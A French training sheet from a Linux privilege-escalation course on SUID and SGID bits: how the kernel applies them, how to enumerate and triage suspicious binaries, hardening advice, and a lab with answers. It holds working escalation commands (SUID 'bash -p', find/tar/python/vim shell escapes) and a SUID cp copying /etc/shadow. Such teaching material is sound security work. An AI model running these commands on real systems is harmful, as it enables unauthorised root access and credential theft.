# 2.3 — Bits SUID et SGID

> Fiche du chapitre 2.3 du module [02 — Linux : Privilege Escalation](README.md).
> Plan complet : [README.md#plan](README.md#plan).

## Objectifs opérationnels

À la fin de cette fiche, je dois être capable de :

1. **Expliquer ce que le noyau fait à l'`execve()`** d'un binaire setuid, et pourquoi le bit est
   ignoré sur un script.
2. **Énumérer les binaires SUID et SGID** sans faux négatif, en connaissant les trois syntaxes de
   `find -perm` et le piège de la correspondance exacte.
3. **Trier une liste de binaires SUID** : légitime (paquet, hash connu) contre suspect (hors
   paquet, nom imitant un outil système, dans `/opt` ou `/home`).
4. **Exploiter un SUID mal placé** avec GTFOBins, en sachant pourquoi certaines commandes échouent
   — le shell qui abandonne ses privilèges, le montage `nosuid`, le chargeur dynamique.
5. **Durcir** : inventaire, suppression des bits inutiles, `nosuid`, capabilities, surveillance de
   la création de nouveaux bits.

Sorties mesurées sur un conteneur Debian (uid 10001, `find` 4.10, bash 5.2).

## Le mécanisme

### Setuid : le noyau change l'euid à l'exécution

Quand un processus appelle `execve()` sur un fichier, le noyau lit le mode du fichier. Si le bit
setuid (`04000`) est présent, il fixe l'**euid du nouveau processus à l'uid du propriétaire du
fichier**. Si le bit setgid (`02000`) est présent, il fixe l'**egid au groupe du fichier**.

```text
$ ls -l /usr/bin/passwd /usr/bin/sudo
-rwsr-xr-x 1 root root 68208 ... /usr/bin/passwd
-rwsr-xr-x 1 root root 297144 ... /usr/bin/sudo
```

`passwd` doit écrire `/etc/shadow`, que seul root peut modifier : il est donc setuid root, et c'est
légitime. Le raisonnement vaut pour `su`, `mount`, `chsh`, `gpasswd`. Ces binaires sont **conçus**
pour tourner en root et vérifient eux-mêmes qui les appelle.

C'est exactement pourquoi un SUID suspect est si grave : le binaire n'a aucune raison de vérifier
l'appelant, et rien ne l'empêche d'exécuter ce qu'on lui demande.

```text
$ find / -xdev -type f -perm -4000 2>/dev/null | sort
/usr/bin/chfn
/usr/bin/chsh
/usr/bin/gpasswd
/usr/bin/mount
/usr/bin/newgrp
/usr/bin/passwd
/usr/bin/su
/usr/bin/sudo
/usr/bin/umount
/usr/lib/dbus-1.0/dbus-daemon-launch-helper
```

Dix binaires, tous attribuables à un paquet : c'est la liste saine d'une Debian minimale. Un
onzième binaire dans `/opt` serait le vrai signal.

### Trois nuances qui décident du succès

**Le bit ne vaut que pour le propriétaire du fichier.** Un binaire SUID appartenant à `dev` donne
les droits de `dev`, pas ceux de root. C'est une élévation latérale, pas verticale — utile quand
même pour lire les fichiers de `dev`.

**Les scripts sont ignorés.** Le noyau ne gère pas le setuid sur un script à *shebang* : c'est
l'interpréteur qui s'exécute, et il tourne avec mes droits. Le bit reste affiché, il ne fait rien.

```bash
printf '#!/bin/sh\nid\n' > script-suid.sh
chmod 4755 script-suid.sh
ls -l script-suid.sh
./script-suid.sh
```

```text
-rwsr-xr-x 1 openhands openhands 13 ... script-suid.sh
uid=10001(openhands) gid=10001(openhands) groups=10001(openhands),27(sudo)
```

**Les montages peuvent annuler les bits.** Une partition montée `nosuid` neutralise setuid et
setgid ; `noexec` interdit l'exécution. C'est la première chose à vérifier quand un SUID « ne
marche pas » : `findmnt -no TARGET,OPTIONS /chemin`.

### SGID : le groupe, et les répertoires

Sur un **fichier**, setgid donne l'egid du groupe propriétaire au processus :

```text
$ ls -l cat-labgrp secret-labgrp.txt
-rwxr-sr-x 1 root labgrp ... cat-labgrp
-rw-r----- 1 root labgrp ... secret-labgrp.txt

$ cat secret-labgrp.txt
cat: secret-labgrp.txt: Permission denied

$ ./cat-labgrp secret-labgrp.txt
secret-du-groupe-labgrp
```

Je ne suis pas dans `labgrp`, donc `cat` échoue ; la copie SGID de `cat` s'exécute avec
egid = `labgrp` et lit le fichier.

Sur un **répertoire**, le bit `s` change bien plus de choses : tout fichier créé dedans hérite du
groupe du répertoire, et les sous-répertoires naissent SGID eux aussi.

```text
$ stat -c '%A %U:%G %n' partage partage/notes.txt
drwxrws--- root:sudo partage
-rw-r--r-- openhands:sudo partage/notes.txt
```

Mon `umask` est 0022, le fichier aurait dû naître `openhands:openhands`. Il est `openhands:sudo`
parce que le répertoire est SGID : c'est ainsi qu'on partage un dossier entre plusieurs comptes
d'un même groupe sans `chown` manuel — et c'est aussi une façon de faire fuiter des fichiers vers
un groupe privilégié.

## Énumération manuelle

### Les trois syntaxes de `-perm`, et le piège

```bash
find /usr/bin -maxdepth 1 -perm 4000        # exactement 04000 : PIEGE
find /usr/bin -maxdepth 1 -perm -4000       # au moins le bit setuid
find /usr/bin -maxdepth 1 -perm /u=s        # équivalent moderne
```

```text
$ find /usr/bin -maxdepth 1 -perm 4000
$ find /usr/bin -maxdepth 1 -perm -4000 | sort
/usr/bin/chfn
/usr/bin/chsh
/usr/bin/gpasswd
/usr/bin/mount
/usr/bin/newgrp
/usr/bin/passwd
/usr/bin/su
/usr/bin/sudo
/usr/bin/umount
```

La première commande ne renvoie **rien**. Elle cherche un mode exactement égal à `4000`, alors
qu'un binaire SUID est en `4755`, `4750` ou `4711`. C'est le faux négatif le plus courant de
l'énumération : on croit n'avoir rien trouvé alors qu'on a mal demandé.

Forme à retenir, avec une sortie stable :

```bash
find / -xdev \( -perm -4000 -o -perm -2000 \) -type f -printf '%M %u:%g %6s  %p\n' 2>/dev/null
```

`-xdev` évite de descendre dans les montages (`/proc`, partages réseau) ; `2>/dev/null` masque les
erreurs de permission, qui ne sont pas des résultats.

### Trier : le binaire est-il légitime ?

Trois vérifications, dans cet ordre.

#### 1. Le paquet

```bash
dpkg -S /usr/bin/su /opt/privlab23/restore
```

```text
util-linux: /usr/bin/su
dpkg-query: no path found matching pattern /opt/privlab23/restore
```

`dpkg -S` dit qui possède le fichier. Un binaire SUID sans paquet est le premier suspect — ou
l'application maison qu'on a installée à la main.

#### 2. L'empreinte

Comparer avec le jumeau système repère un binaire renommé pour se faire passer pour autre chose :

```bash
sha256sum /opt/privlab23/restore /bin/bash
```

```text
223fe8564b60636bc738b6178d3ba9a50ef7d791266b0efae6363bb716e4c47f  /opt/privlab23/restore
223fe8564b60636bc738b6178d3ba9a50ef7d791266b0efae6363bb716e4c47f  /bin/bash
```

Même empreinte : `restore` est un `bash` renommé, et son nom ment.

#### 3. L'intégrité

`dpkg -V` signale les fichiers modifiés depuis l'installation. Attention au bruit : sur une image
conteneur, il rapporte surtout des fichiers de documentation absents. Ce qui compte, ce sont les
lignes `??5??????` sur un binaire de `/usr/bin` : l'empreinte ne correspond plus au paquet.

### Le reste de la surface

```bash
find / -xdev -perm -6000 -type f 2>/dev/null        # SUID + SGID en même temps
getcap -r / 2>/dev/null                             # capabilities (chapitre 2.4)
```

Les capabilities font le travail des SUID avec une granularité plus fine, et sont tout aussi
dangereuses : `cap_setuid+ep` sur un binaire vaut un setuid root.

## Exploitation pas à pas

### Cas A — SUID bash

Si un `bash` (ou un `sh`, `dash`, `ksh`) porte le bit setuid et appartient à root, l'élévation est
immédiate — à une condition près.

```text
$ ls -l /opt/privlab23/restore
-rwsr-xr-x 1 root root ... /opt/privlab23/restore

$ /opt/privlab23/restore -c id
uid=10001(openhands) gid=10001(openhands) groups=10001(openhands),27(sudo)

$ /opt/privlab23/restore -p -c id
uid=10001(openhands) gid=10001(openhands) euid=0(root) groups=10001(openhands),27(sudo)
```

Sans `-p`, bash **abandonne** volontairement les privilèges dès qu'il détecte euid ≠ ruid : c'est
une protection historique contre les scripts SUID. Avec `-p`, il les conserve et n'ignore pas
l'environnement. C'est la différence entre « j'ai trouvé un SUID » et « j'ai root ».

### Cas B — SUID `find`, et le piège du shell

`find` exécute des commandes. En SUID root, il les exécute avec euid 0 — mais l'enfant hérite
**aussi** d'un ruid à 10001, et le shell qu'on lance décide alors de ce qu'il fait.

```text
$ find /tmp/lab02 -maxdepth 0 -exec /bin/sh -c 'id -u' \;
10001

$ find /tmp/lab02 -maxdepth 0 -exec /bin/sh -p -c 'id -u' \;
0
```

Le mécanisme est vérifiable avec un programme qui affiche les deux identifiants :

```text
$ find /tmp/lab02 -maxdepth 0 -exec ./probe-nosuid \;
ruid=10001 euid=0
```

`find` a bien transmis euid 0 ; c'est `/bin/sh` sans `-p` qui l'a jeté. La règle générale : quand
l'euid est élevé mais le ruid non, **chaque** programme de la chaîne peut abandonner les
privilèges, et les interpréteurs le font.

À comparer avec le cas `sudo` du chapitre 2.2 : là, `sudo` fixe ruid **et** euid à 0, donc le
shell n'a rien à abandonner et `-p` est inutile.

```mermaid
flowchart TD
    A["Binaire SUID root trouvé"] --> B{"Script à shebang ?"}
    B -- "oui" --> Z["Bit ignoré par le noyau :<br/>piste fermée"]
    B -- "non" --> C{"Appartient<br/>à root ?"}
    C -- "non" --> Y["Droits du propriétaire<br/>seulement : latéral"]
    C -- "oui" --> D{"Paquet Debian<br/>et hash connu ?"}
    D -- "non" --> E["Suspect : analyser<br/>ses options et son comportement"]
    D -- "oui" --> F{"Dans GTFOBins ?"}
    F -- "non" --> Z
    F -- "oui" --> G["Tester l'option documentée<br/>-p, -exec, --script, :!sh"]
    G --> H{"euid obtenu<br/>= 0 ?"}
    H -- "non" --> I["Vérifier nosuid,<br/>le drop de privilèges,<br/>AT_SECURE"]
    H -- "oui" --> J["Root"]
```

### Cas C — les autres binaires de GTFOBins

| Binaire | Commande | Remarque |
| --- | --- | --- |
| `bash`, `sh`, `dash` | `./bash -p` | `-p` obligatoire |
| `find` | `./find . -exec /bin/sh -p \; -quit` | `-p` pour le shell |
| `cp` | `./cp /etc/shadow /tmp/s` | copie avec les droits de root |
| `python3`, `perl`, `ruby` | `./python3 -c 'import os; os.setuid(0); os.system("/bin/sh")'` | l'interpréteur ne dépose pas |
| `vim` | `./vim -c ':!sh'` | exécute une commande shell |
| `tar` | `./tar -cf /dev/null /tmp --checkpoint-action=exec=/bin/sh` | exécution pendant l'archivage |
| `env` | `./env /bin/sh -p` | relais direct |
| `less`, `more`, `man` | `!sh` dans la pagination | nécessite un terminal |

Deux vérifications avant de conclure : le montage n'est pas `nosuid`, et le binaire n'est pas
protégé par `AT_SECURE` (le noyau positionne cet indicateur dès que euid ≠ ruid, et le chargeur
dynamique refuse alors `LD_PRELOAD` et `LD_LIBRARY_PATH`).

```text
$ findmnt -no TARGET,OPTIONS /tmp
/tmp    rw,relatime
```

Ici rien de bloquant : le SUID fonctionne. Sur un `/tmp` monté `nosuid`, le même binaire serait
inerte.

## Remédiation

- **Inventaire mensuel** des bits `4000` et `2000`, comparé à une liste de référence par
  distribution. Tout écart est un ticket, pas une note.
- **Supprimer les bits inutiles** : `chmod u-s` sur ce qui n'en a pas besoin, `g-s` sur les
  répertoires partagés qui n'ont pas à l'être.
- **`nosuid` sur les montages d'utilisateurs** : `/tmp`, `/var/tmp`, `/home`, et tout partage
  réseau. Une seule option de montage supprime une famille entière d'attaques.
- **Remplacer par des capabilities** quand le besoin est précis (`cap_net_raw+ep` plutôt que
  setuid root sur un sniffer), et auditer les capabilities comme les SUID.
- **Vérifier l'intégrité** : `dpkg -V`, `debsums`, ou une FIM (AIDE) sur `/usr/bin`, `/usr/local`,
  `/opt`.
- **Surveiller la création** : une règle `auditd` sur `chmod` avec les bits setuid, ou un watch
  `inotify` sur `/usr/local/bin` et `/opt`, transforme une élévation en alerte.
- **Former les développeurs** : « je mets setuid pour éviter les problèmes de permissions » est
  la phrase qui crée l'incident.

## Lab — trois SUID, une seule piste

**But** : trier trois binaires SUID et obtenir root par le bon.

**Mise en place** (conteneur ou VM jetable) :

```bash
sudo rm -rf /opt/privlab23
sudo install -d -m 755 /opt/privlab23
sudo install -m 4755 /bin/bash /opt/privlab23/restore
sudo install -m 4755 /usr/bin/cp /opt/privlab23/sync
sudo install -m 4755 /usr/bin/true /opt/privlab23/status
ls -l /opt/privlab23
```

**Questions**

1. Combien de binaires SUID dans `/opt/privlab23` ? Donnez la commande qui répond sans ambiguïté.
2. Lequel des trois donne un shell root, et avec quelle option ? Pourquoi l'option est-elle
   nécessaire ?
3. Lequel permet de lire `/etc/shadow` sans obtenir de shell ?
4. Lequel est un leurre, et à quoi le reconnaît-on avant même de l'exécuter ?

<details>
<summary>Correction</summary>

**Question 1** — l'énumération, en mode « au moins le bit setuid » (jamais `-perm 4000`) :

```bash
find /opt/privlab23 -perm -4000 -type f -printf '%M %u:%g %6s  %p\n'
```

```text
-rwsr-xr-x root:root 1298416  /opt/privlab23/restore
-rwsr-xr-x root:root  43432  /opt/privlab23/status
-rwsr-xr-x root:root 149960  /opt/privlab23/sync
```

**Question 4 d'abord — identifier les leurres** : l'empreinte et le paquet.

```bash
sha256sum /opt/privlab23/restore /bin/bash /opt/privlab23/sync /usr/bin/cp /opt/privlab23/status /usr/bin/true
dpkg -S /opt/privlab23/restore
```

```text
223fe8564b60636bc738b6178d3ba9a50ef7d791266b0efae6363bb716e4c47f  /opt/privlab23/restore
223fe8564b60636bc738b6178d3ba9a50ef7d791266b0efae6363bb716e4c47f  /bin/bash
5a3a8808bab81a67c6ac578670f5608595f1569948d4dc7d7d604c1d08d596d9  /opt/privlab23/sync
5a3a8808bab81a67c6ac578670f5608595f1569948d4dc7d7d604c1d08d596d9  /usr/bin/cp
b381cc8c55ec524b9fa92897f0882e855357468b4a763519cec47e05994d61ff  /opt/privlab23/status
b381cc8c55ec524b9fa92897f0882e855357468b4a763519cec47e05994d61ff  /usr/bin/true
dpkg-query: no path found matching pattern /opt/privlab23/restore
```

`restore` est un `bash` renommé, `sync` un `cp`, `status` un `true`. Le leurre est `status` :
même exécuté en root, `true` ne fait rien — `$?` vaut 0 et c'est tout. Aucun paquet ne possède ces
fichiers : dans la vraie vie, c'est le signal qui déclenche l'analyse.

**Question 2 — `restore`, avec `-p` :**

```bash
/opt/privlab23/restore -p -c id
```

```text
uid=10001(openhands) gid=10001(openhands) euid=0(root) groups=10001(openhands),27(sudo)
```

Sans `-p`, bash s'exécute en `uid=10001` — il abandonne l'euid 0. C'est la seule subtilité de
cette piste, et c'est celle qu'on oublie en copiant une commande trouvée en ligne.

**Question 3 — `sync`, un `cp` SUID :**

```bash
/opt/privlab23/sync /etc/shadow /tmp/shadow.copy
head -c 30 /tmp/shadow.copy
```

```text
root:*:20761:0:99999:7:::
daem
```

`cp` s'exécute avec euid 0 et lit un fichier que je ne peux pas ouvrir. Pas de shell, mais l'accès
en lecture (ou en écriture, avec une cible bien choisie) suffit souvent : clés SSH, `authorized_keys`,
`/etc/passwd`.

**Nettoyage** :

```bash
sudo rm -rf /opt/privlab23 /tmp/shadow.copy
```

</details>

## Ce qu'il faut retenir

Un bit setuid fait passer l'euid à celui du propriétaire ; sur un binaire root, c'est root. Le
piège n'est pas dans l'énumération (`-perm -4000`, jamais `-perm 4000`) mais dans l'exploitation :
les interpréteurs abandonnent les privilèges sauf `-p`, les scripts sont ignorés, et un montage
`nosuid` annule tout. Trier avant d'exploiter : paquet, empreinte, GTFOBins.
